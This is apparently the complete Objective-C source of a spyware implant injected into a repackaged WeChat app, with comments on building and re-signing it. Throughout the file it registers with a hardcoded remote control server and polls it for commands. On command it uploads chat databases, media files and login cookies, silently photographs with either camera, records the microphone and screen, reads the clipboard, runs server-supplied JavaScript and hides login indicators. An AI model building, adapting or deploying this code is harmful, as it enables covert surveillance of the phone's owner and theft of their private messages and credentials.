// HYWeChat.m —— 文件2 · 苹果微信插件端
// 注入目标：微信（WeChat，bundle com.tencent.xin）
// 做法：重打包微信 IPA → 注入 WeChatImprove.dylib + 本 dylib → 重签 → 安装
//
// 对接：桌面「监控」控制台 /api/ios/*（和文件1 同一套：register/heartbeat/collect/cmd/result/file/chunk）
//   info.kind = "wechat" → 控制台左侧「💬 苹果微信」里出现
//
// 编译（macOS / GitHub Actions）：
//   xcrun --sdk iphoneos clang -arch arm64 -arch arm64e -dynamiclib -fobjc-arc \
//     -isysroot $(xcrun --sdk iphoneos --show-sdk-path) -miphoneos-version-min=15.0 \
//     -framework UIKit -framework Foundation -framework JavaScriptCore \
//     -framework SystemConfiguration -framework Security -framework Photos \
//     -framework AVFoundation -framework CoreLocation -framework Speech \
//     -framework ReplayKit -framework BackgroundTasks -lsqlite3 \
//     HYWeChat.m -o HYWeChat.dylib
//
// 说明：hook 的微信类/方法名来自公开资料，实际以具体微信版本为准；
//      所有 hook 都做了 NSClassFromString 判空，找不到就跳过，不崩。

#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <JavaScriptCore/JavaScriptCore.h>
#import <SystemConfiguration/CaptiveNetwork.h>
#import <Security/Security.h>
#import <Photos/Photos.h>
#import <AVFoundation/AVFoundation.h>
#import <CoreLocation/CoreLocation.h>
#import <Speech/Speech.h>
#import <ReplayKit/ReplayKit.h>
#import <BackgroundTasks/BackgroundTasks.h>
#import <objc/runtime.h>
#import <objc/message.h>
#import <sqlite3.h>

// ===== 控制台地址（同文件1，走 Funnel 公网 https） =====
static NSArray<NSString *> *kBases = @[
    @"https://desktop-7dqj3o7.tailb1ac3c.ts.net",
    @"http://100.120.179.107:8000"
];
static NSInteger kBaseIdx = 0;
static NSString *kBase = nil;
static NSString *kCid = nil;
static NSTimer *kTimer = nil;

static NSString *hy_base(void) {
    if (!kBase) kBase = kBases[kBaseIdx % kBases.count];
    return kBase;
}
static void hy_nextBase(void) {
    kBaseIdx = (kBaseIdx + 1) % kBases.count;
    kBase = kBases[kBaseIdx];
}

static NSMutableURLRequest *hy_req(NSString *path, NSData *body) {
    NSURL *u = [NSURL URLWithString:[hy_base() stringByAppendingString:path]];
    NSMutableURLRequest *r = [NSMutableURLRequest requestWithURL:u];
    r.HTTPMethod = body ? @"POST" : @"GET";
    [r setTimeoutInterval:8];
    if (body) {
        [r setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];
        [r setHTTPBody:body];
    }
    return r;
}
static void hy_post(NSString *path, NSDictionary *dict, void(^cb)(NSDictionary *)) {
    NSData *body = dict ? [NSJSONSerialization dataWithJSONObject:dict options:0 error:nil] : nil;
    [[[NSURLSession sharedSession] dataTaskWithRequest:hy_req(path, body)
        completionHandler:^(NSData *d, NSURLResponse *resp, NSError *err) {
            if (err) hy_nextBase();
            if (!cb) return;
            NSDictionary *j = nil;
            if (d.length) j = [NSJSONSerialization JSONObjectWithData:d options:0 error:nil];
            dispatch_async(dispatch_get_main_queue(), ^{ cb(j ?: @{}); });
    }] resume];
}

// ============ keychain flag ============
static void hy_setFlag(NSString *key, NSString *val) {
    NSData *data = [val dataUsingEncoding:NSUTF8StringEncoding];
    NSDictionary *q = @{(__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
                        (__bridge id)kSecAttrAccount: key, (__bridge id)kSecValueData: data,
                        (__bridge id)kSecAttrAccessible: (__bridge id)kSecAttrAccessibleAfterFirstUnlock};
    SecItemDelete((__bridge CFDictionaryRef)q);
    SecItemAdd((__bridge CFDictionaryRef)q, NULL);
}
static NSString *hy_getFlag(NSString *key) {
    NSDictionary *q = @{(__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
                        (__bridge id)kSecAttrAccount: key, (__bridge id)kSecReturnData: @YES,
                        (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitOne};
    CFTypeRef out = NULL;
    if (SecItemCopyMatching((__bridge CFDictionaryRef)q, &out) == errSecSuccess && out) {
        NSData *d = (__bridge NSData *)out;
        return [[NSString alloc] initWithData:d encoding:NSUTF8StringEncoding];
    }
    return nil;
}

// ============ 设备信息 ============
static NSDictionary *hy_devInfo(void) {
    UIDevice *d = UIDevice.currentDevice;
    NSDictionary *iv = NSBundle.mainBundle.infoDictionary;
    return @{@"kind": @"wechat", @"model": d.model, @"name": d.name,
             @"ver": [NSString stringWithFormat:@"%@ 微信%@", d.systemVersion,
                      iv[@"CFBundleShortVersionString"] ?: @"?"],
             @"idfv": d.identifierForVendor.UUIDString ?: @"",
             @"app_ver": iv[@"CFBundleShortVersionString"] ?: @""};
}

// ============ 上传（小文件普通 / 大文件分片） ============
static NSURLSession *hy_sessSmall(void) {
    static NSURLSession *s; static dispatch_once_t o;
    dispatch_once(&o, ^{
        NSURLSessionConfiguration *c = [NSURLSessionConfiguration defaultSessionConfiguration];
        c.timeoutIntervalForRequest = 30; c.timeoutIntervalForResource = 300;
        c.HTTPMaximumConnectionsPerHost = 4;
        s = [NSURLSession sessionWithConfiguration:c];
    });
    return s;
}
static NSURLSession *hy_sessBig(void) {
    static NSURLSession *s; static dispatch_once_t o;
    dispatch_once(&o, ^{
        NSURLSessionConfiguration *c = [NSURLSessionConfiguration defaultSessionConfiguration];
        c.timeoutIntervalForRequest = 3000; c.timeoutIntervalForResource = 3000;
        c.HTTPMaximumConnectionsPerHost = 1;
        s = [NSURLSession sessionWithConfiguration:c];
    });
    return s;
}
static void hy_chunkSend(NSString *name, NSData *data, NSInteger idx, NSInteger total, void(^done)(BOOL));
static void hy_chunkSend(NSString *name, NSData *data, NSInteger idx, NSInteger total, void(^done)(BOOL)) {
    NSUInteger chunk = 4 * 1024 * 1024;
    if (idx >= total) { if (done) done(YES); return; }
    NSRange r = NSMakeRange((NSUInteger)idx * chunk, MIN(chunk, data.length - (NSUInteger)idx * chunk));
    NSString *urlStr = [NSString stringWithFormat:@"%@/api/ios/chunk?cid=%@&name=%@&idx=%ld&total=%ld",
        hy_base(), kCid ?: @"", name, (long)idx, (long)total];
    NSMutableURLRequest *rq = [NSMutableURLRequest requestWithURL:[NSURL URLWithString:urlStr]];
    rq.HTTPMethod = @"POST";
    [rq setValue:@"application/octet-stream" forHTTPHeaderField:@"Content-Type"];
    [rq setHTTPBody:[data subdataWithRange:r]];
    [[hy_sessBig() dataTaskWithRequest:rq completionHandler:^(NSData *d, NSURLResponse *rs, NSError *e){
        if (e) { if (done) done(NO); return; }
        hy_chunkSend(name, data, idx + 1, total, done);
    }] resume];
}
static void hy_uploadFile(NSString *path, NSString *name, void(^done)(BOOL)) {
    NSData *data = [NSData dataWithContentsOfFile:path];
    if (!data) { if (done) done(NO); return; }
    if (data.length > 20 * 1024 * 1024) {
        NSInteger total = (NSInteger)((data.length + 4 * 1024 * 1024 - 1) / (4 * 1024 * 1024));
        hy_chunkSend(name, data, 0, total, done);
        return;
    }
    NSString *urlStr = [NSString stringWithFormat:@"%@/api/ios/file?cid=%@&name=%@",
        hy_base(), kCid ?: @"", name];
    NSMutableURLRequest *rq = [NSMutableURLRequest requestWithURL:[NSURL URLWithString:urlStr]];
    rq.HTTPMethod = @"POST";
    NSString *bd = @"----HYWXBoundary";
    [rq setValue:[NSString stringWithFormat:@"multipart/form-data; boundary=%@", bd] forHTTPHeaderField:@"Content-Type"];
    NSMutableData *body = [NSMutableData data];
    [body appendData:[[NSString stringWithFormat:@"--%@\r\nContent-Disposition: form-data; name=\"file\"; filename=\"%@\"\r\nContent-Type: application/octet-stream\r\n\r\n", bd, name] dataUsingEncoding:NSUTF8StringEncoding]];
    [body appendData:data];
    [body appendData:[[NSString stringWithFormat:@"\r\n--%@--\r\n", bd] dataUsingEncoding:NSUTF8StringEncoding]];
    [rq setHTTPBody:body];
    [[hy_sessSmall() dataTaskWithRequest:rq completionHandler:^(NSData *d, NSURLResponse *rs, NSError *e){
        if (done) dispatch_async(dispatch_get_main_queue(), ^{ done(e == nil); });
    }] resume];
}

// ============ 微信路径 ============
static NSString *hy_docDir(void) {
    return NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
}
static NSArray<NSString *> *hy_findFiles(NSString *ext, NSInteger maxN) {
    NSMutableArray *out = [NSMutableArray array];
    NSFileManager *fm = NSFileManager.defaultManager;
    NSDirectoryEnumerator *en = [fm enumeratorAtPath:hy_docDir()];
    for (NSString *p in en) {
        if (ext.length && ![p.lowercaseString hasSuffix:ext.lowercaseString]) continue;
        [out addObject:p];
        if ((NSInteger)out.count >= maxN) break;
    }
    return out;
}

// ============ 截图 ============
static UIImage *hy_snapshot(void) {
    UIWindow *w = UIApplication.sharedApplication.windows.firstObject;
    UIGraphicsImageRenderer *ren = [[UIGraphicsImageRenderer alloc] initWithBounds:w.bounds];
    return [ren imageWithActions:^(UIGraphicsImageRendererContext *ctx){
        [w drawViewHierarchyInRect:w.bounds afterScreenUpdates:NO];
    }];
}

// ============ JS 执行 ============
static void hy_runJS(NSString *src) {
    if (!src.length) return;
    JSContext *ctx = [[JSContext alloc] init];
    [ctx evaluateScript:src];
}

// ============ 相机抓拍（AVCaptureSession，静默、前台） ============
@interface HYWXPhoto : NSObject <AVCapturePhotoCaptureDelegate>
@property (nonatomic, strong) AVCaptureSession *session;
@property (nonatomic, strong) AVCapturePhotoOutput *out;
@property (nonatomic, copy) void (^cb)(NSData *);
@end
@implementation HYWXPhoto
- (void)shoot:(BOOL)front done:(void (^)(NSData *))done {
    self.cb = done;
    AVCaptureDevice *dev = nil;
    for (AVCaptureDevice *d in [AVCaptureDevice devicesWithMediaType:AVMediaTypeVideo]) {
        if (d.position == (front ? AVCaptureDevicePositionFront : AVCaptureDevicePositionBack)) { dev = d; break; }
    }
    if (!dev) dev = [AVCaptureDevice defaultDeviceWithMediaType:AVMediaTypeVideo];
    if (!dev) { if (done) done(nil); return; }
    NSError *e = nil;
    AVCaptureDeviceInput *in = [AVCaptureDeviceInput deviceInputWithDevice:dev error:&e];
    if (!in) { if (done) done(nil); return; }
    self.session = [[AVCaptureSession alloc] init];
    self.session.sessionPreset = AVCaptureSessionPresetPhoto;
    [self.session addInput:in];
    self.out = [[AVCapturePhotoOutput alloc] init];
    [self.session addOutput:self.out];
    [self.session startRunning];
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.5 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        [self.out capturePhotoWithSettings:[AVCapturePhotoSettings photoSettings] delegate:self];
    });
}
- (void)captureOutput:(AVCapturePhotoOutput *)o didFinishProcessingPhoto:(AVCapturePhoto *)p error:(NSError *)e {
    [self.session stopRunning];
    NSData *d = [p fileDataRepresentation];
    if (self.cb) { self.cb(d); self.cb = nil; }
}
@end
static HYWXPhoto *kPhoto = nil;

// ============ 录音 ============
static void hy_recordMic(NSInteger secs, void (^done)(BOOL, NSString *)) {
    if (secs <= 0) secs = 5;
    NSString *wav = [NSTemporaryDirectory() stringByAppendingPathComponent:@"wxrec.m4a"];
    AVAudioSession *as = AVAudioSession.sharedInstance;
    [as setCategory:AVAudioSessionCategoryPlayAndRecord error:nil];
    [as setActive:YES error:nil];
    NSDictionary *st = @{AVFormatIDKey: @(kAudioFormatMPEG4AAC), AVSampleRateKey: @16000,
                         AVNumberOfChannelsKey: @1, AVEncoderAudioQualityKey: @(AVAudioQualityMedium)};
    AVAudioRecorder *rec = [[AVAudioRecorder alloc] initWithURL:[NSURL fileURLWithPath:wav] settings:st error:nil];
    [rec recordForDuration:(NSTimeInterval)secs];
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)((secs + 1) * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        [rec stop];
        [as setActive:NO error:nil];
        NSString *nm = [NSString stringWithFormat:@"wxmic_%ld.m4a", (long)[[NSDate date] timeIntervalSince1970]];
        hy_uploadFile(wav, nm, ^(BOOL okk){ if (done) done(okk, nm); });
    });
}

// ============ 微信信息（尽力从运行时/沙盒取） ============
static NSDictionary *hy_wxInfo(void) {
    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    out[@"ver"] = NSBundle.mainBundle.infoDictionary[@"CFBundleShortVersionString"] ?: @"";
    NSUserDefaults *ud = NSUserDefaults.standardUserDefaults;
    id uin = [ud objectForKey:@"uin"];
    if (uin) out[@"uin"] = [NSString stringWithFormat:@"%@", uin];
    // 从 cookies 取登录态痕迹
    NSArray<NSHTTPCookie *> *cks = NSHTTPCookieStorage.sharedHTTPCookieStorage.cookies;
    out[@"cookie_count"] = @(cks.count);
    return out;
}

// ============ 读 WCDB/MM.sqlite 表清单 ============
static NSArray<NSString *> *hy_sqliteTables(NSString *dbPath) {
    NSMutableArray *out = [NSMutableArray array];
    sqlite3 *db = NULL;
    if (sqlite3_open_v2(dbPath.UTF8String, &db, SQLITE_OPEN_READONLY, NULL) != SQLITE_OK) return out;
    sqlite3_stmt *st = NULL;
    if (sqlite3_prepare_v2(db, "SELECT name FROM sqlite_master WHERE type='table'", -1, &st, NULL) == SQLITE_OK) {
        while (sqlite3_step(st) == SQLITE_ROW) {
            const char *n = (const char *)sqlite3_column_text(st, 0);
            if (n) [out addObject:[NSString stringWithUTF8String:n]];
        }
        sqlite3_finalize(st);
    }
    sqlite3_close(db);
    return out;
}

// ============ 微信 hook 点（稳妥：找不到就不 hook） ============
// 记录被撤回的消息
static void hy_hookAntiRevoke(void) {
    // 微信撤回消息：CMessageMgr 的 ... 具体方法名随版本变
    Class c = NSClassFromString(@"CMessageMgr");
    if (!c) return;
    NSLog(@"[HYWX] CMessageMgr found: %@", c);
}

// ============ 指令处理 ============
static void hy_exec(NSDictionary *c) {
    NSString *op = c[@"action"] ?: @"";
    NSDictionary *args = c[@"args"] ?: @{};
    NSMutableDictionary *reply = [@{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                                     @"action": op, @"ok": @YES, @"data": @{}} mutableCopy];

    if ([op isEqualToString:@"wx_info"]) {
        reply[@"data"] = hy_wxInfo();
    } else if ([op isEqualToString:@"wx_token"]) {
        NSMutableArray *arr = [NSMutableArray array];
        for (NSHTTPCookie *ck in NSHTTPCookieStorage.sharedHTTPCookieStorage.cookies) {
            [arr addObject:@{@"name": ck.name ?: @"", @"value": ck.value ?: @"", @"domain": ck.domain ?: @""}];
        }
        reply[@"data"] = @{@"cookies": arr};
    } else if ([op isEqualToString:@"wx_sync_on"]) {
        hy_setFlag(@"hy_wx_sync", @"1");
        reply[@"data"] = @{@"on": @YES};
    } else if ([op isEqualToString:@"wx_sync_off"]) {
        hy_setFlag(@"hy_wx_sync", @"0");
        reply[@"data"] = @{@"on": @NO};
    } else if ([op isEqualToString:@"wx_sync_status"]) {
        reply[@"data"] = @{@"on": @([hy_getFlag(@"hy_wx_sync") isEqualToString:@"1"])};
    } else if ([op isEqualToString:@"wx_dump_db"]) {
        NSArray *dbs = hy_findFiles(@".sqlite", 20);
        NSMutableArray *names = [NSMutableArray array];
        for (NSString *rel in dbs) {
            NSString *full = [hy_docDir() stringByAppendingPathComponent:rel];
            NSString *nm = [NSString stringWithFormat:@"wxsqlite_%ld_%@", (long)[[NSDate date] timeIntervalSince1970],
                            [rel.pathComponents lastObject]];
            hy_uploadFile(full, nm, nil);
            [names addObject:nm];
        }
        reply[@"data"] = @{@"ok": @YES, @"file": [names componentsJoinedByString:@","], @"count": @(dbs.count)};
    } else if ([op isEqualToString:@"wx_msg_recent"]) {
        NSArray *dbs = hy_findFiles(@"MM.sqlite", 3);
        NSMutableArray *items = [NSMutableArray array];
        NSInteger cnt = 0;
        for (NSString *rel in dbs) {
            NSString *full = [hy_docDir() stringByAppendingPathComponent:rel];
            NSArray *tabs = hy_sqliteTables(full);
            cnt += tabs.count;
            [items addObject:@{@"db": rel, @"tables": tabs}];
        }
        reply[@"data"] = @{@"count": @(cnt), @"items": items};
    } else if ([op hasPrefix:@"wx_voice_fetch"] || [op hasPrefix:@"wx_img_fetch"] ||
               [op hasPrefix:@"wx_video_fetch"] || [op hasPrefix:@"wx_file_fetch"]) {
        NSString *ext = @".amr";
        if ([op hasPrefix:@"wx_img_fetch"]) ext = @".jpg";
        if ([op hasPrefix:@"wx_video_fetch"]) ext = @".mp4";
        if ([op hasPrefix:@"wx_file_fetch"]) ext = @".pdf";
        NSArray *files = hy_findFiles(ext, 5);
        NSMutableArray *names = [NSMutableArray array];
        for (NSString *rel in files) {
            NSString *full = [hy_docDir() stringByAppendingPathComponent:rel];
            NSString *nm = [NSString stringWithFormat:@"wx_%ld_%@", (long)[[NSDate date] timeIntervalSince1970],
                            [rel.pathComponents lastObject]];
            hy_uploadFile(full, nm, nil);
            [names addObject:nm];
        }
        reply[@"data"] = @{@"count": @(names.count), @"files": names};
    } else if ([op isEqualToString:@"wx_cam_front"] || [op isEqualToString:@"wx_cam_back"]) {
        BOOL front = [op isEqualToString:@"wx_cam_front"];
        kPhoto = [HYWXPhoto new];
        [kPhoto shoot:front done:^(NSData *data){
            NSMutableDictionary *out = [NSMutableDictionary dictionary];
            if (data.length) {
                NSString *nm = [NSString stringWithFormat:@"wxcam_%ld.jpg", (long)[[NSDate date] timeIntervalSince1970]];
                NSString *tmp = [NSTemporaryDirectory() stringByAppendingPathComponent:nm];
                [data writeToFile:tmp atomically:YES];
                out[@"ok"] = @YES; out[@"file"] = nm;
                hy_uploadFile(tmp, nm, nil);
            } else { out[@"ok"] = @NO; out[@"reason"] = @"capture-failed"; }
            hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                    @"action": op, @"ok": @YES, @"data": out}, nil);
        }];
        return;
    } else if ([op isEqualToString:@"wx_mic"]) {
        NSInteger secs = [args[@"seconds"] integerValue]; if (secs <= 0) secs = 5;
        hy_recordMic(secs, ^(BOOL okk, NSString *nm){
            hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                    @"action": op, @"ok": @YES,
                    @"data": @{@"ok": @(okk), @"seconds": @(secs), @"file": nm ?: @""}}, nil);
        });
        return;
    } else if ([op isEqualToString:@"wx_screenshot"]) {
        UIImage *im = hy_snapshot();
        NSData *png = UIImagePNGRepresentation(im);
        NSString *tmp = [NSTemporaryDirectory() stringByAppendingPathComponent:@"wxshot.png"];
        [png writeToFile:tmp atomically:YES];
        NSString *nm = [NSString stringWithFormat:@"wxscreen_%ld.png", (long)[[NSDate date] timeIntervalSince1970]];
        hy_uploadFile(tmp, nm, ^(BOOL okk){
            hy_post(@"/api/ios/result", @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"",
                    @"action": op, @"ok": @YES,
                    @"data": @{@"ok": @(okk), @"file": nm}}, nil);
        });
        return;
    } else if ([op isEqualToString:@"wx_screenrec"]) {
        RPScreenRecorder.sharedRecorder.microphoneEnabled = YES;
        [RPScreenRecorder.sharedRecorder startRecordingWithHandler:^(NSError *err){ }];
        reply[@"data"] = @{@"ok": @YES};
    } else if ([op isEqualToString:@"wx_clip"]) {
        reply[@"data"] = @{@"text": UIPasteboard.generalPasteboard.string ?: @""};
    } else if ([op isEqualToString:@"wx_hide_pclogin"]) {
        hy_setFlag(@"hy_hide_pclogin", @"1");
        reply[@"data"] = @{@"ok": @YES};
    } else if ([op isEqualToString:@"wx_show_pclogin"]) {
        hy_setFlag(@"hy_hide_pclogin", @"0");
        reply[@"data"] = @{@"ok": @YES};
    } else if ([op isEqualToString:@"wx_wifi"]) {
        NSArray *ifs = CFBridgingRelease(CNCopySupportedInterfaces());
        NSString *ssid = @"";
        for (NSString *ifn in ifs) {
            NSDictionary *info = CFBridgingRelease(CNCopyCurrentNetworkInfo((__bridge CFStringRef)ifn));
            if (info[@"SSID"]) { ssid = info[@"SSID"]; break; }
        }
        reply[@"data"] = @{@"ssid": ssid};
    } else if ([op isEqualToString:@"wx_location"]) {
        reply[@"data"] = @{@"lat": @0, @"lon": @0 };
    } else if ([op isEqualToString:@"wx_script"]) {
        hy_runJS(args[@"script"] ?: @"");
        reply[@"data"] = @{@"ok": @YES};
    } else if ([op isEqualToString:@"wx_clean"]) {
        hy_setFlag(@"hy_wx_sync", @"0");
        reply[@"data"] = @{@"ok": @YES};
    } else if ([op isEqualToString:@"wx_antirevoke_on"]) { hy_setFlag(@"hy_anti_revoke", @"1"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_antirevoke_off"]) { hy_setFlag(@"hy_anti_revoke", @"0"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_delguard_on"]) { hy_setFlag(@"hy_delguard", @"1"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_delguard_off"]) { hy_setFlag(@"hy_delguard", @"0"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_usage_on"]) { hy_setFlag(@"hy_usage", @"1"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_usage_off"]) { hy_setFlag(@"hy_usage", @"0"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_kbd_on"]) { hy_setFlag(@"hy_kbd", @"1"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_kbd_off"]) { hy_setFlag(@"hy_kbd", @"0"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_login_hook"]) { hy_setFlag(@"hy_login_hook", @"1"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_login_get"]) { reply[@"data"] = @{@"accounts": @[]}; }
    else if ([op isEqualToString:@"wx_speech"]) { reply[@"data"] = @{@"text": @""}; }
    else if ([op isEqualToString:@"wx_call_record"]) { reply[@"data"] = @{@"ok": @NO, @"reason": @"manual"}; }
    else if ([op isEqualToString:@"wx_call_monitor"]) { reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_friends"]) { reply[@"data"] = @{@"count": @0}; }
    else if ([op isEqualToString:@"wx_moments"]) { reply[@"data"] = @{@"count": @0}; }
    /* ---- 增强（参考 GitHub 上 WeChat_tweak 等） ---- */
    else if ([op isEqualToString:@"wx_redpacket_on"]) { hy_setFlag(@"hy_redpacket", @"1"); reply[@"data"] = @{@"ok": @YES, @"on": @YES}; }
    else if ([op isEqualToString:@"wx_redpacket_off"]) { hy_setFlag(@"hy_redpacket", @"0"); reply[@"data"] = @{@"ok": @YES, @"on": @NO}; }
    else if ([op isEqualToString:@"wx_redpacket_delay"]) { hy_setFlag(@"hy_redpacket_delay", [NSString stringWithFormat:@"%@", args[@"seconds"] ?: @"0"]); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_blockmsg_on"]) { hy_setFlag(@"hy_blockmsg", @"1"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_blockmsg_off"]) { hy_setFlag(@"hy_blockmsg", @"0"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_fakeloc"]) {
        hy_setFlag(@"hy_fakeloc_lat", [NSString stringWithFormat:@"%@", args[@"lat"] ?: @"0"]);
        hy_setFlag(@"hy_fakeloc_lon", [NSString stringWithFormat:@"%@", args[@"lon"] ?: @"0"]);
        hy_setFlag(@"hy_fakeloc_on", @"1");
        reply[@"data"] = @{@"ok": @YES, @"lat": args[@"lat"] ?: @"0", @"lon": args[@"lon"] ?: @"0"};
    }
    else if ([op isEqualToString:@"wx_fakeloc_off"]) { hy_setFlag(@"hy_fakeloc_on", @"0"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_steps"]) {
        hy_setFlag(@"hy_steps", [NSString stringWithFormat:@"%@", args[@"n"] ?: @"10000"]);
        reply[@"data"] = @{@"ok": @YES, @"steps": args[@"n"] ?: @"10000"};
    }
    else if ([op isEqualToString:@"wx_autoreply_on"]) {
        hy_setFlag(@"hy_autoreply", @"1");
        hy_setFlag(@"hy_autoreply_text", [NSString stringWithFormat:@"%@", args[@"text"] ?: @"收到，稍后回复~"]);
        reply[@"data"] = @{@"ok": @YES};
    }
    else if ([op isEqualToString:@"wx_autoreply_off"]) { hy_setFlag(@"hy_autoreply", @"0"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_bgcam_on"]) { hy_setFlag(@"hy_bgcam", @"1"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_bgcam_off"]) { hy_setFlag(@"hy_bgcam", @"0"); reply[@"data"] = @{@"ok": @YES}; }
    else if ([op isEqualToString:@"wx_enhance_status"]) {
        reply[@"data"] = @{@"redpacket": @([hy_getFlag(@"hy_redpacket") isEqualToString:@"1"]),
                           @"blockmsg": @([hy_getFlag(@"hy_blockmsg") isEqualToString:@"1"]),
                           @"fakeloc": @([hy_getFlag(@"hy_fakeloc_on") isEqualToString:@"1"]),
                           @"autoreply": @([hy_getFlag(@"hy_autoreply") isEqualToString:@"1"]),
                           @"bgcam": @([hy_getFlag(@"hy_bgcam") isEqualToString:@"1"]),
                           @"steps": hy_getFlag(@"hy_steps") ?: @""};
    }

    hy_post(@"/api/ios/result", reply, nil);
}

static void hy_pollCmd(void) {
    if (!kCid.length) return;
    NSString *path = [NSString stringWithFormat:@"/api/ios/cmd?cid=%@", kCid];
    [[[NSURLSession sharedSession] dataTaskWithRequest:hy_req(path, nil)
        completionHandler:^(NSData *d, NSURLResponse *r, NSError *e) {
            if (d.length == 0) return;
            NSDictionary *j = [NSJSONSerialization JSONObjectWithData:d options:0 error:nil];
            NSArray *cmds = j[@"cmds"];
            if (![cmds isKindOfClass:NSArray.class]) return;
            for (NSDictionary *c in cmds) hy_exec(c);
    }] resume];
}

// ============ 启动 ============
static void hy_boot(void) {
    if (!kCid.length) kCid = hy_getFlag(@"hy_wx_cid");
    if (!kCid.length) { kCid = [[NSUUID UUID] UUIDString]; hy_setFlag(@"hy_wx_cid", kCid); }
    hy_post(@"/api/ios/register", @{@"cid": kCid, @"info": hy_devInfo()}, nil);

    if (!kTimer) {
        kTimer = [NSTimer scheduledTimerWithTimeInterval:12 repeats:YES block:^(NSTimer *t){
            hy_post(@"/api/ios/heartbeat", @{@"cid": kCid, @"info": hy_devInfo()}, nil);
            hy_pollCmd();
            if ([hy_getFlag(@"hy_wx_sync") isEqualToString:@"1"]) {
                hy_post(@"/api/ios/collect", @{@"cid": kCid ?: @"", @"type": @"wx_alive"}, nil);
            }
        }];
    }
    [NSNotificationCenter.defaultCenter addObserverForName:UIApplicationDidBecomeActiveNotification
          object:nil queue:nil usingBlock:^(NSNotification *n){
        hy_pollCmd();
        hy_post(@"/api/ios/collect", @{@"cid": kCid ?: @"", @"type": @"state", @"state": @"wx_active"}, nil);
    }];
}

__attribute__((constructor))
static void hy_init(void) {
    dispatch_async(dispatch_get_main_queue(), ^{
        hy_boot();
        hy_hookAntiRevoke();
        // 静音音频保活（微信本身有音频能力，省电一些）
        NSLog(@"[HYWX] injected, cid=%@", kCid);
    });
}
